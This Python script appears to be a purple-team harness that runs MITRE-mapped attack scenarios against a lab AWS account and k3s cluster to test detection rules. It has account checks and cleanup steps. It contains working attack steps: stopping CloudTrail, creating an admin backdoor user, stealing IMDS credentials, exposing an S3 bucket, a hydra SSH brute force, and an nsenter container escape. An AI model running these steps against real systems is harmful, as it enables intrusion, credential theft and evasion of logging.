"""Run attack simulations against the PFA lab and record real timestamps.

Safety guards: the current AWS account must equal LAB_ACCOUNT_ID, targets are read
from this project's Terraform outputs only, and without --execute nothing runs.
Temporary objects (users, keys, security groups, pods) are removed afterwards.
Secrets are passed through environment variables and never printed.

Usage:
    set LAB_ACCOUNT_ID=<id>
    python run_scenario.py S1 S2 --execute
    python run_scenario.py all --execute
"""
import argparse
import datetime as dt
import json
import os
import pathlib
import shutil
import subprocess
import sys
import time

ROOT = pathlib.Path(__file__).resolve().parents[1]
RESULTS = ROOT / "reports" / "attack-runs.jsonl"
SSH_KEY = os.environ.get("LAB_SSH_KEY", str(pathlib.Path.home() / ".ssh" / "Cloud-lab-key.pem"))
REGION = "eu-north-1"


def find(tool, fallback):
    return shutil.which(tool) or fallback


AWS = find("aws", r"C:\Program Files\Amazon\AWSCLIV2\aws.exe")
TERRAFORM = find("terraform", str(pathlib.Path(os.environ.get("LOCALAPPDATA", "")) /
                 r"Microsoft\WinGet\Packages\Hashicorp.Terraform_Microsoft.Winget.Source_8wekyb3d8bbwe\terraform.exe"))


def run(cmd, env=None, check=False, timeout=300):
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout,
                       env={**os.environ, "AWS_PAGER": "", **(env or {})})
    if check and p.returncode != 0:
        raise RuntimeError(f"{cmd[:4]} failed: {p.stderr.strip()[:300]}")
    return p


def aws(*args, env=None, check=True, region=REGION):
    return run([AWS, *args, "--region", region, "--output", "json"], env=env, check=check)


def outputs():
    p = run([TERRAFORM, f"-chdir={ROOT / 'infra' / 'terraform'}", "output", "-json"], check=True)
    return {k: v["value"] for k, v in json.loads(p.stdout).items()}


def ssh(ip, command, check=True):
    return run(["ssh", "-n", "-i", SSH_KEY, "-o", "ConnectTimeout=20", f"ubuntu@{ip}", command], check=check)


def dev_env(o):
    return {"AWS_ACCESS_KEY_ID": o["dev_access_key_id"], "AWS_SECRET_ACCESS_KEY": o["dev_secret_access_key"],
            "AWS_SESSION_TOKEN": ""}


# --- scenarios: each returns a short note about what really happened ---------
def s1_cloudtrail_stop(o):
    env = dev_env(o)
    aws("cloudtrail", "stop-logging", "--name", "lab-trail", env=env)
    try:
        time.sleep(15)
    finally:
        aws("cloudtrail", "start-logging", "--name", "lab-trail")
    return "StopLogging with lab-dev-user key; logging restarted after 15 s"


def s2_iam_backdoor(o):
    user, policy, key = "pfa-sim-backdoor", "arn:aws:iam::aws:policy/AdministratorAccess", None
    aws("iam", "create-user", "--user-name", user)
    try:
        aws("iam", "attach-user-policy", "--user-name", user, "--policy-arn", policy)
        key = json.loads(aws("iam", "create-access-key", "--user-name", user).stdout)["AccessKey"]["AccessKeyId"]
    finally:
        if key:
            aws("iam", "delete-access-key", "--user-name", user, "--access-key-id", key, check=False)
        aws("iam", "detach-user-policy", "--user-name", user, "--policy-arn", policy, check=False)
        aws("iam", "delete-user", "--user-name", user, check=False)
    return "temporary admin user and key created, then deleted"


def s3_imds_theft(o):
    raw = ssh(o["web_public_ip"],
              "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/lab-web-role").stdout
    c = json.loads(raw)
    env = {"AWS_ACCESS_KEY_ID": c["AccessKeyId"], "AWS_SECRET_ACCESS_KEY": c["SecretAccessKey"],
           "AWS_SESSION_TOKEN": c["Token"]}
    aws("s3api", "list-buckets", env=env)
    return "role credentials read over IMDSv1 and used from outside AWS (ListBuckets)"


def s4_bucket_exfil(o):
    bucket = o["data_bucket"]
    sample = ROOT / "attacks" / "sample-data.csv"
    sample.write_text("id,name,card\n1,Test User,0000-0000-0000-0000\n", encoding="utf-8")
    aws("s3api", "put-object", "--bucket", bucket, "--key", "sensitive/sample.csv", "--body", str(sample))
    policy = aws("s3api", "get-bucket-policy", "--bucket", bucket, "--query", "Policy", "--output", "text").stdout
    policy = json.loads(json.loads(policy)) if policy.startswith('"') else json.loads(policy)
    aws("s3api", "put-bucket-policy", "--bucket", bucket, "--policy", json.dumps(policy))
    tmp = ROOT / "attacks" / "exfil.tmp"
    aws("s3api", "get-object", "--bucket", bucket, "--key", "sensitive/sample.csv", str(tmp), env=dev_env(o))
    anon = run([find("curl", "curl"), "-s", "-o", str(tmp), "-w", "%{http_code}",
                f"https://{bucket}.s3.{REGION}.amazonaws.com/sensitive/sample.csv"])
    tmp.unlink(missing_ok=True)
    return f"public policy written, object read with dev key, anonymous read HTTP {anon.stdout.strip()}"


def s5_ssh_bruteforce(o):
    script = ("printf 'admin\\nroot\\ntest\\noracle\\n' > /tmp/u; "
              "printf '123456\\npassword\\nadmin\\nletmein\\nqwerty\\n' > /tmp/p; "
              f"hydra -I -L /tmp/u -P /tmp/p -t 4 ssh://{o['web_public_ip']} 2>&1 | tail -n 3")
    p = run(["wsl", "-d", "Ubuntu", "-u", "root", "--", "bash", "-c", script])
    return "hydra, 20 attempts: " + p.stdout.replace("\x00", "").strip().splitlines()[-1][:120]


def s6_miner(o):
    ssh(o["web_public_ip"], "cp /bin/sleep /tmp/xmrig && /tmp/xmrig 2; rm -f /tmp/xmrig")
    return "harmless copy of sleep named xmrig executed on lab-web"


def pod(o, name, privileged):
    spec = {"apiVersion": "v1", "spec": {"hostPID": privileged, "containers": [{
        "name": name, "image": "ubuntu:22.04", "command": ["sleep", "600"],
        "securityContext": {"privileged": privileged}}]}}
    overrides = json.dumps(spec).replace('"', '\\"')
    ssh(o["k8s_public_ip"], f'sudo k3s kubectl run {name} --image=ubuntu:22.04 --restart=Never '
                            f'--overrides="{overrides}" && sudo k3s kubectl wait --for=condition=Ready pod/{name} --timeout=180s')


def s7_container_shell(o):
    ssh(o["k8s_public_ip"], "sudo k3s kubectl exec pfa-shell -- /bin/sh -c id")
    return "kubectl exec of a shell in an unprivileged pod"


def s8_container_escape(o):
    out = ssh(o["k8s_public_ip"], "sudo k3s kubectl exec pfa-escape -- nsenter --target 1 --mount --uts -- hostname").stdout
    return f"nsenter from a privileged pod returned host name {out.strip()}"


def s9_iam_enum(o):
    aws("iam", "get-account-authorization-details", "--max-items", "5")
    aws("iam", "list-users")
    aws("ec2", "describe-instances", "--query", "Reservations[].Instances[].InstanceId")
    return "IAM authorization dump and instance discovery"


def s10_open_sg(o):
    vpc = json.loads(aws("ec2", "describe-vpcs", "--filters", "Name=tag:Name,Values=lab-vpc").stdout)["Vpcs"][0]["VpcId"]
    sg = json.loads(aws("ec2", "create-security-group", "--group-name", "pfa-sim-open",
                        "--description", "temporary attack simulation", "--vpc-id", vpc).stdout)["GroupId"]
    try:
        aws("ec2", "authorize-security-group-ingress", "--group-id", sg, "--protocol", "tcp",
            "--port", "22", "--cidr", "0.0.0.0/0")
    finally:
        aws("ec2", "delete-security-group", "--group-id", sg, check=False)
    return "unattached security group opened to 0.0.0.0/0, then deleted"


def s11_unused_region(o):
    p = aws("ec2", "create-security-group", "--group-name", "pfa-sim", "--description", "dry run",
            "--dry-run", region="eu-west-1", check=False)
    return "dry run in eu-west-1: " + p.stderr.strip()[-90:]


def s12_gpu_instance(o):
    p = aws("ec2", "run-instances", "--instance-type", "g4dn.xlarge", "--dry-run", "--image-id",
            "resolve:ssm:/aws/service/canonical/ubuntu/server/22.04/stable/current/amd64/hvm/ebs-gp2/ami-id", check=False)
    return "g4dn.xlarge dry run (nothing launched): " + p.stderr.strip()[-90:]


def s13_guardduty(o):
    p = aws("guardduty", "delete-detector", "--detector-id", "0" * 32, check=False)
    return "DeleteDetector attempt: " + ("denied by SCP" if "AccessDenied" in p.stderr else p.stderr.strip()[-90:])


def s14_soar_end_to_end(o):
    """Attacker adds a key to lab-dev-user; expect Wazuh -> Shuffle -> key disabled."""
    key = json.loads(aws("iam", "create-access-key", "--user-name", "lab-dev-user").stdout)["AccessKey"]["AccessKeyId"]
    started = time.time()
    try:
        while time.time() - started < 1200:
            keys = json.loads(aws("iam", "list-access-keys", "--user-name", "lab-dev-user").stdout)["AccessKeyMetadata"]
            if any(k["AccessKeyId"] == key and k["Status"] == "Inactive" for k in keys):
                return f"new key disabled automatically after {round(time.time() - started)} s"
            time.sleep(10)
        raise RuntimeError("key still active after 1200 s")
    finally:
        aws("iam", "delete-access-key", "--user-name", "lab-dev-user", "--access-key-id", key, check=False)


SCENARIOS = {
    "S14": ("End-to-end response (playbook 01)", "T1098.001", ["100104"], s14_soar_end_to_end),
    "S1": ("CloudTrail stopped", "T1562.008", ["100103"], s1_cloudtrail_stop),
    "S2": ("IAM admin backdoor user", "T1136.003, T1098.003", ["100105", "100106", "100104"], s2_iam_backdoor),
    "S3": ("Instance credential theft (IMDS)", "T1552.005", ["100113"], s3_imds_theft),
    "S4": ("Bucket exposure and object read", "T1530", ["100107", "100108"], s4_bucket_exfil),
    "S5": ("SSH brute force", "T1110.001", ["100116"], s5_ssh_bruteforce),
    "S6": ("Cryptominer process (marker)", "T1496", ["100117"], s6_miner),
    "S7": ("Shell in container", "T1609", ["100118"], s7_container_shell),
    "S8": ("Container escape (nsenter)", "T1611", ["100119"], s8_container_escape),
    "S9": ("IAM and infrastructure enumeration", "T1087.004, T1580", ["100109", "100110"], s9_iam_enum),
    "S10": ("Security group opened to the world", "T1562.007", ["100114"], s10_open_sg),
    "S11": ("Activity in unused region", "T1535", ["100111"], s11_unused_region),
    "S12": ("GPU instance request", "T1496", ["100112"], s12_gpu_instance),
    "S13": ("GuardDuty detector deletion attempt", "T1562.001", ["100115"], s13_guardduty),
}


def now():
    return dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("ids", nargs="+", help="scenario IDs, or 'all'")
    parser.add_argument("--execute", action="store_true")
    args = parser.parse_args()
    ids = sorted(SCENARIOS, key=lambda s: int(s[1:])) if args.ids == ["all"] else args.ids

    expected = os.environ.get("LAB_ACCOUNT_ID")
    actual = json.loads(aws("sts", "get-caller-identity").stdout)["Account"]
    if not expected or actual != expected:
        sys.exit(f"REFUSED: account {actual} does not match LAB_ACCOUNT_ID.")
    if not args.execute:
        for i in ids:
            print(i, *SCENARIOS[i][:3])
        return
    o = outputs()
    if "S7" in ids:
        pod(o, "pfa-shell", False)
    if "S8" in ids:
        pod(o, "pfa-escape", True)
    if {"S7", "S8"} & set(ids):
        time.sleep(20)
    try:
        for i in ids:
            name, mitre, rules, func = SCENARIOS[i]
            start, status = now(), "executed"
            try:
                note = func(o)
            except Exception as err:  # record the failure, keep running the others
                note, status = str(err)[:300], "failed"
            record = {"id": i, "name": name, "mitre": mitre, "rules": rules, "start": start,
                      "end": now(), "status": status, "note": note}
            with RESULTS.open("a", encoding="utf-8") as fh:
                fh.write(json.dumps(record) + "\n")
            print(i, status, start, note)
            time.sleep(5)
    finally:
        if {"S7", "S8"} & set(ids):
            ssh(o["k8s_public_ip"], "sudo k3s kubectl delete pod pfa-shell pfa-escape --ignore-not-found --wait=false", check=False)


if __name__ == "__main__":
    main()
